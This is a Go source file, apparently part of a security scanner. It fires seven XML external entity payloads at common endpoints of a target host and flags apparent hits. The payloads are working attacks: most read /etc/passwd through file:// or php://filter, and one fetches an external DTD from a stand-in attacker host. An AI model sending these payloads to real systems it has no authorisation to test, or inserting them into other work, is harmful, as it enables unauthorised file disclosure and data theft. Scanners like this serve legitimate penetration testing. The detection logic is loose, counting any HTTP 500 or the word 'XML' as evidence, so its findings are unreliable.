package scanner

import (
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

type XXEResult struct {
	URL         string `json:"url"`
	Param       string `json:"param,omitempty"`
	PayloadType string `json:"payload_type"`
	Detected    bool   `json:"detected"`
	Evidence    string `json:"evidence,omitempty"`
	Method      string `json:"method"`
}

var xxePayloads = []struct {
	name  string
	body  string
	ctype string
}{
	{"Classic XXE", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`, "application/xml"},
	{"XXE with PHP base64", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>`, "application/xml"},
	{"XXE OOB", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/xxe.dtd"> %xxe;]><root>&ext;</root>`, "application/xml"},
	{"XXE parameter entity", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><root>test</root>`, "application/xml"},
	{"XXE XInclude", `<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></root>`, "application/xml"},
	{"XXE SVG", `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>`, "image/svg+xml"},
	{"XXE SOAP", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><SOAP-ENV:Body><foo>&xxe;</foo></SOAP-ENV:Body>`, "text/xml"},
}

func ScanXXE(host string, timeout int) []XXEResult {
	var results []XXEResult

	endpoints := []struct {
		url    string
		method string
	}{
		{fmt.Sprintf("https://%s/", host), "POST"},
		{fmt.Sprintf("https://%s/api/", host), "POST"},
		{fmt.Sprintf("https://%s/api/v1/", host), "POST"},
		{fmt.Sprintf("https://%s/soap", host), "POST"},
		{fmt.Sprintf("https://%s/xmlrpc.php", host), "POST"},
	}

	client := &http.Client{
		Timeout: time.Duration(timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	seen := map[string]bool{}

	for _, ep := range endpoints {
		for _, payload := range xxePayloads {
			key := ep.url + "|" + payload.name
			if seen[key] {
				continue
			}
			seen[key] = true

			req, _ := http.NewRequest(ep.method, ep.url, strings.NewReader(payload.body))
			req.Header.Set("Content-Type", payload.ctype)
			req.Header.Set("User-Agent", "Mozilla/5.0")
			req.Header.Set("Accept", "*/*")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 20000))
			resp.Body.Close()

			bodyStr := string(body)
			evidence := ""

			indicators := []string{"root:x:0:0", "bin:x:1:1", "daemon:x:2:2",
				"cm9vd", "file:///", "ENTITY", "xxe", "XML", "parser",
				"xmlParse", "XMLParse", "simplexml", "DOMDocument"}

			for _, ind := range indicators {
				if strings.Contains(bodyStr, ind) {
					evidence = ind
					break
				}
			}

			if evidence != "" || resp.StatusCode == 500 {
				if evidence == "" {
					evidence = fmt.Sprintf("HTTP %d", resp.StatusCode)
				}
				results = append(results, XXEResult{
					URL:         ep.url,
					Param:       "xml_body",
					PayloadType: payload.name,
					Detected:    evidence != "",
					Evidence:    evidence,
					Method:      ep.method,
				})
			}
		}
	}

	return results
}
